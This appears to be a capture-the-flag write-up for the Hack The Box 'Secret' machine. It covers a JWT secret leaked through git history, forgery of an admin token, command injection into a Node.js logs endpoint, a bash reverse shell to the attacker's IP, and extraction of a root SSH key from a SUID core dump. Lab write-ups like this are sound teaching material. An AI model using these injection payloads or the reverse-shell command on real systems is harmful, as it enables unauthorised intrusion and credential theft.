# Secret

> 🌐 **Web version (formatted with diagrams):** [imagitech.online/writeups/hackthebox/secret](https://imagitech.online/writeups/hackthebox/secret)

[Machine link](https://app.hackthebox.com/machines/Secret)

> An easy Linux machine combining source disclosure, Git history secrets, HS256 JWT forgery, Node.js command injection, and SUID core-dump privilege escalation.

---

## Machine Information

| | |
|---|---|
| **Name** | Secret |
| **Platform** | Hack The Box |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Release Date** | 2021-10-30 |
| **Retire Date** | 2022-03-26 |
| **IP** | `10.129.93.226` |
| **Attack vector** | `.git` history `TOKEN_SECRET` leak, JWT forgery (`theadmin`), `/api/logs` `exec()` command injection, SUID `/opt/count` core-dump leak |

---

## Summary

**Secret** is an easy Linux machine that chains a leaked source archive into full root access. The website exposes `/download/files.zip`; the archive contains a `.git` directory whose history reveals the JWT signing secret `TOKEN_SECRET`. Using it, we forge an HS256 token with `name` set to `theadmin` and reach the admin-only `/api/logs` endpoint. Its `file` parameter is passed straight to `exec()`, so command injection gives us a reverse shell as `dasith`. Finally, the SUID binary `/opt/count` is crashed with `SIGSEGV`, and its core dump in `/var/crash` leaks root's SSH private key, which we use to log in as root.

---

## Enumeration

### Nmap Scan

```console
$ nmap -sC -A 10.129.93.226
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-10 05:02 EST
Nmap scan report for 10.129.93.226
Host is up (0.076s latency).
Not shown: 997 closed tcp ports (conn-refused)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 97:af:61:44:10:89:b9:53:f0:80:3f:d7:19:b1:e2:9c (RSA)
|   256 95:ed:65:8d:cd:08:2b:55:dd:17:51:31:1e:3e:18:12 (ECDSA)
|_  256 33:7b:c1:71:d3:33:0f:92:4e:83:5a:1f:52:02:93:5e (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-title: DUMB Docs
|_http-server-header: nginx/1.18.0 (Ubuntu)
3000/tcp open  http    Node.js (Express middleware)
|_http-title: DUMB Docs
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 15.51 seconds
```

![DUMB Docs web application on port 80](../../../screenshots/secret-homepage.png)

### Task 1

**Which software is listening on port 80?**

**Answer:** `nginx`

### Task 2

**Which software is listening on port 3000? (Do not include the "." in the name.)**

**Answer:** `nodejs`

### Task 3

**The source code for the site includes which folder that is associated with repositories?**

With `Ctrl + U`, view the source of the website: at line 223 we find a download path, `/download/files.zip`.

![Page source showing the /download/files.zip archive link](../../../screenshots/secret-source-download.png)

Download the file, extract it, and inspect its contents to find the `.git` directory.

```console
$ cd Downloads/
$ unzip files.zip
Archive:  files.zip
   creating: local-web/
   creating: local-web/node_modules/
[output truncated]
$ ls
files.zip  local-web
$ cd local-web/
$ ls -la
total 116
drwxrwxr-x   8 xzdreamer xzdreamer  4096 Sep  3  2021 .
drwx------   3 xzdreamer xzdreamer  4096 Dec 10 06:10 ..
-rw-rw-r--   1 xzdreamer xzdreamer    72 Sep  3  2021 .env
drwxrwxr-x   8 xzdreamer xzdreamer  4096 Sep  8  2021 .git
-rw-rw-r--   1 xzdreamer xzdreamer   885 Sep  3  2021 index.js
drwxrwxr-x   2 xzdreamer xzdreamer  4096 Aug 13  2021 model
drwxrwxr-x 201 xzdreamer xzdreamer  4096 Aug 13  2021 node_modules
-rw-rw-r--   1 xzdreamer xzdreamer   491 Aug 13  2021 package.json
-rw-rw-r--   1 xzdreamer xzdreamer 69452 Aug 13  2021 package-lock.json
drwxrwxr-x   4 xzdreamer xzdreamer  4096 Sep  3  2021 public
drwxrwxr-x   2 xzdreamer xzdreamer  4096 Sep  3  2021 routes
drwxrwxr-x   4 xzdreamer xzdreamer  4096 Aug 13  2021 src
-rw-rw-r--   1 xzdreamer xzdreamer   651 Aug 13  2021 validations.js
```

**Answer:** `.git`

### Task 4

**When we are dealing with local repositories, which git command can we use to view older commits? (Don't include git in your answer).**

**Answer:** `log`

### Task 5

**Which git commit updates the source to remove sensitive information?**

```console
$ cd .git/
$ git log
commit e297a2797a5f62b6011654cf6fb6ccb6712d2d5b (HEAD -> master)
Author: dasithsv <dasithsv@gmail.com>
Date:   Thu Sep 9 00:03:27 2021 +0530

    now we can view logs from server 😃

commit 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
Author: dasithsv <dasithsv@gmail.com>
Date:   Fri Sep 3 11:30:17 2021 +0530

    removed .env for security reasons
```

**Answer:** `67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78`

### Task 6

**What is the variable that used to hold this secret?**

```console
$ git show 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
commit 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
Author: dasithsv <dasithsv@gmail.com>
Date:   Fri Sep 3 11:30:17 2021 +0530

    removed .env for security reasons

diff --git a/.env b/.env
index fb6f587..31db370 100644
--- a/.env
+++ b/.env
@@ -1,2 +1,2 @@
 DB_CONNECT = 'mongodb://127.0.0.1:27017/auth-web'
-TOKEN_SECRET = gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE
+TOKEN_SECRET = secret
```

**Answer:** `TOKEN_SECRET`

### Task 7

**Which endpoint is vulnerable to command injection?**

```console
$ git show e297a2797a5f62b6011654cf6fb6ccb6712d2d5b
[output truncated]
+router.get('/logs', verifytoken, (req, res) => {
+    const file = req.query.file;
+    const userinfo = { name: req.user }
+    const name = userinfo.name.name;
+
+    if (name == 'theadmin'){
+        const getLogs = `git log --oneline ${file}`;
+        exec(getLogs, (err , output) =>{
+            if(err){
+                res.status(500).send(err);
+                return
+            }
+            res.json(output);
+        })
+    }
+    else{
+        res.json({
+            role: {
+                role: "you are normal user",
+                desc: userinfo.name.name
+            }
+        })
+    }
 })

[output truncated]
```

**Answer:** `/logs`

### Task 8

**Which user must a JWT token show in order to use /logs?**

**Answer:** `theadmin`

### Task 9: User Flag

Now we'd follow the dumb docs to create an account:

```http
Request                              Response
-----------------------------------  -----------------------------------
POST /api/user/register HTTP/1.1     HTTP/1.1 200 OK
Host: 10.129.93.226                  Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json       Content-Type: application/json;
                                     charset=utf-8
Content-Length: 75                   Content-Length: 17
                                     X-Powered-By: Express

{
    "name": "joseph",
    "email": "joseph@gmail.com",
    "password": "password"
}
                                     {"user":"joseph"}
```

![Registering a new user via POST /api/user/register](../../../screenshots/secret-register.png)

After creating an account, then we login:

```http
Request                              Response
-----------------------------------  -----------------------------------
POST /api/user/login HTTP/1.1        HTTP/1.1 200 OK
Host: 10.129.93.226                  Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json       Content-Type: text/html;
Content-Length: 56                   charset=utf-8
                                     X-Powered-By: Express
{                                    auth-token: eyJhbGciOiJIUzI1NiIsInR
    "email": "joseph@gmail.com",     5cCI6IkpXVCJ9.eyJfaWQiOiI2YjFhYTlmY
    "password": "password"           Tg4NWE0MjA0Nzg3NjUwYzkiLCJuYW1lIjoi
}                                    am9zZXBoIiwiZW1haWwiOiJqb3NlcGhAZ21
                                     haWwuY29tIiwiaWF0IjoxNzk2OTA5NjgyfQ
                                     .-d7nCUdI6QoSo215pnNZ8LD0CCx4Ny8n08
                                     rLwC61KRs
                                     Content-Length: 207

                                     eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ
                                     9.eyJfaWQiOiI2YjFhYTlmYTg4NWE0MjA0N
                                     zg3NjUwYzkiLCJuYW1lIjoiam9zZXBoIiwi
                                     ZW1haWwiOiJqb3NlcGhAZ21haWwuY29tIiw
                                     iaWF0IjoxNzk2OTA5NjgyfQ.-d7nCUdI6Qo
                                     So215pnNZ8LD0CCx4Ny8n08rLwC61KRs
```

![Logging in via POST /api/user/login to obtain an auth-token JWT](../../../screenshots/secret-login-jwt.png)

Having got our JWT, when we run it on `/api/priv` it returns our account role and desc:

```http
Request                              Response
-----------------------------------  -----------------------------------
GET /api/priv HTTP/1.1               HTTP/1.1 200 OK
Host: 10.129.93.226                  Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json       Content-Type: application/json;
Content-Length: 0                    charset=utf-8
auth-token: eyJhbGciOiJIUzI1NiIsInR  Content-Length: 55
5cCI6IkpXVCJ9.eyJfaWQiOiI2YjFhYTlmY  X-Powered-By: Express
Tg4NWE0MjA0Nzg3NjUwYzkiLCJuYW1lIjoi
am9zZXBoIiwiZW1haWwiOiJqb3NlcGhAZ21  {"role":{"role":"you are normal use
haWwuY29tIiwiaWF0IjoxNzk2OTA5NjgyfQ  r","desc":"joseph"}}
.-d7nCUdI6QoSo215pnNZ8LD0CCx4Ny8n08
rLwC61KRs
```

![Checking role on /api/priv with the normal user JWT](../../../screenshots/secret-priv-user.png)

When we visit `jwt.io` and input our JWT to view its structure, we see:

**Decoded Header:**

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

**Decoded Payload:**

```json
{
  "_id": "6b1aa9fa885a4204787650c9",
  "name": "joseph",
  "email": "joseph@gmail.com",
  "iat": 1796909682
}
```

![Inspecting the JWT header and payload on jwt.io](../../../screenshots/secret-jwt-decode.png)

Now let's forge our own JWT using the secret we recovered from the git history:

```console
git show 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
commit 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
Author: dasithsv <dasithsv@gmail.com>
Date:   Fri Sep 3 11:30:17 2021 +0530

    removed .env for security reasons

diff --git a/.env b/.env
index fb6f587..31db370 100644
--- a/.env
+++ b/.env
@@ -1,2 +1,2 @@
 DB_CONNECT = 'mongodb://127.0.0.1:27017/auth-web'
-TOKEN_SECRET = gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE
```

On `jwt.io`, we head to the `JWT Encoder` section, add our current token, replace the name with `theadmin` and enter the secret in the secret input.

![Forging an admin JWT with name set to theadmin and the leaked TOKEN_SECRET](../../../screenshots/secret-jwt-forge.png)

Having got a new token, we test it on the `/api/priv` endpoint:

```http
Request                              Response
-----------------------------------  -----------------------------------
GET /api/priv HTTP/1.1               HTTP/1.1 200 OK
Host: 10.129.93.226                  Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json       Content-Type: application/json;
Content-Length: 0                    charset=utf-8
auth-token: eyJhbGciOiJIUzI1NiIsInR  Content-Length: 76
5cCI6IkpXVCJ9.eyJfaWQiOiI2YjFhYTlmY  X-Powered-By: Express
Tg4NWE0MjA0Nzg3NjUwYzkiLCJuYW1lIjoi
dGhlYWRtaW4iLCJlbWFpbCI6Impvc2VwaEB  {"creds":{"role":"admin","username"
nbWFpbC5jb20iLCJpYXQiOjE3OTY5MDk2OD  :"theadmin","desc":"welcome back ad
J9.5dP6LL__s9Kz39fxxbhWf4G5_t-ZZphz  min"}}
RrLHnPB60N4
```

We can see it returned role as `admin` and name as `theadmin`.

![Verifying admin access on /api/priv with the forged JWT](../../../screenshots/secret-priv-admin.png)

Then we test the new JWT on `/api/logs`:

```http
Request                              Response
-----------------------------------  -----------------------------------
GET /api/logs HTTP/1.1               HTTP/1.1 500 Internal Server Error
Host: 10.129.93.226                  Server: nginx/1.18.0 (Ubuntu)
Content-Type: application/json       Content-Type: application/json;
Content-Length: 0                    charset=utf-8
auth-token: eyJhbGciOiJIUzI1NiIsInR  Content-Length: 77
5cCI6IkpXVCJ9.eyJfaWQiOiI2YjFhYTlmY  X-Powered-By: Express
Tg4NWE0MjA0Nzg3NjUwYzkiLCJuYW1lIjoi
dGhlYWRtaW4iLCJlbWFpbCI6Impvc2VwaEB  {"killed":false,"code":128,"signal"
nbWFpbC5jb20iLCJpYXQiOjE3OTY5MDk2OD  :null,"cmd":"git log --oneline unde
J9.5dP6LL__s9Kz39fxxbhWf4G5_t-ZZphz  fined"}
RrLHnPB60N4
```

![Testing the forged JWT on /api/logs returning HTTP 500](../../../screenshots/secret-logs-error.png)

We get a 500 internal server error. Knowing the `/logs` endpoint is vulnerable to injection, we try some commands:

`GET /api/logs?file=;id` returns `"80bf34c fixed typos 🎉\n0c75212 now we can view logs from server 😃\nab3e953 Added the codes\nuid=1000(dasith) gid=1000(dasith) groups=1000(dasith)\n"`, showing our injection works.

![Command injection on /api/logs executing id as dasith](../../../screenshots/secret-logs-id.png)

`GET /api/logs?file=;pwd` tells us we're in `/home/dasith/local-web`.

`GET /api/logs?file=;cd;cat+user.txt` changes to the home directory (`cd`) and prints the user flag (`cat+user.txt`):

![Reading user.txt via command injection on /api/logs](../../../screenshots/secret-user-flag.png)

**Answer:** `b936…8a12`

### Task 10

**What is the non default binary with the Set UID bit enabled?**

To get a reverse shell, we set up a listener:

```console
$ nc -lvnp 4444
Listening on 0.0.0.0 4444
```

Then running `GET /api/logs?file=;bash+-c+'bash+-i+>%26+/dev/tcp/10.10.15.214/4444+0>%261'`, my listener receives a connection:

```console
Connection received on 10.129.93.226 34892
bash: cannot set terminal process group (1144): Inappropriate ioctl for device
bash: no job control in this shell
dasith@secret:~/local-web$ whoami
dasith

dasith@secret:~/local-web$ find / -perm -u=s 2> /dev/null
/usr/bin/pkexec
/usr/bin/sudo
/usr/bin/fusermount
/usr/bin/umount
/usr/bin/mount
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/passwd
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/chsh
/usr/lib/snapd/snap-confine
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
/usr/lib/policykit-1/polkit-agent-helper-1
/opt/count
/snap/snapd/13640/usr/lib/snapd/snap-confine
```

![Reverse shell as dasith and SUID enumeration finding /opt/count](../../../screenshots/secret-suid-count.png)

**Answer:** `/opt/count`

### Task 11

**Which folder stores the core dumps that contain information about what the program was doing right before the crash?**

**Answer:** `/var/crash/`

### Task 12

**Which signal can we send the "count" program to make it crash?**

**Answer:** `SIGSEGV`

### Task 13: Root Flag

Now let's do privilege escalation.

For a fully interactive TTY shell:

```console
dasith@secret:~/local-web$ script /dev/null -c bash
Script started, file is /dev/null
dasith@secret:~/local-web$ ^Z
[3]+  Stopped                 nc -lvnp 4444
$ stty raw -echo; fg
nc -lvnp 4444
dasith@secret:~/local-web$ cd /opt
dasith@secret:/opt$ ls
code.c
count
valgrind.log
```

I ran `cat code.c` and studied the code, then viewed `valgrind.log`:

```console
dasith@secret:/opt$ ./count
Enter source file/directory name: /root/.ssh/id_rsa

Total characters = 2602
Total words      = 45
Total lines      = 39
Save results a file? [y/N]: ^Z
[1]+  Stopped                 ./count
$ ps -e | grep -w "count" | awk -F ' ' '{print$1}'
$ kill -SIGSEGV <PID>
dasith@secret:/opt$ fg
./count
Segmentation fault (core dumped)
```

With the core dumped, we can extract the SSH key:

```console
dasith@secret:/opt$ cd /var/crash/
dasith@secret:/var/crash$ ls
_opt_count.0.crash  _opt_count.1000.crash  _opt_countzz.0.crash
dasith@secret:/var/crash$ head _opt_count
head: cannot open '_opt_count' for reading: No such file or directory
dasith@secret:/var/crash$ head _opt_count.1000.crash
ProblemType: Crash
Architecture: amd64
Date: Thu Dec 10 15:47:16 2026
DistroRelease: Ubuntu 20.04
ExecutablePath: /opt/count
ExecutableTimestamp: 1633601037
ProcCmdline: ./count
ProcCwd: /opt
ProcEnviron:
 SHELL=/bin/sh

dasith@secret:/var/crash$ apport-unpack /var/crash/_opt_count.1000.crash /tmp/crash_unpacked
dasith@secret:/var/crash$ strings /tmp/crash_unpacked/CoreDump | head
CORE
CORE
count
./count
IGISCORE
CORE
ELIFCORE
/opt/count
/opt/count
/opt/count
[SSH key redacted]
```

![Root OpenSSH private key extracted from the /opt/count core dump](../../../screenshots/secret-core-ssh-key.png)

**Locally:**

```console
$ vim key
$ chmod 600 key
$ ssh root@10.129.93.226 -i key
```

```console
root@secret:~# ls
root.txt  snap
root@secret:~# cat root.txt
18b3…fc36
```

![You have solved Secret](../../../screenshots/secret-solved.png)
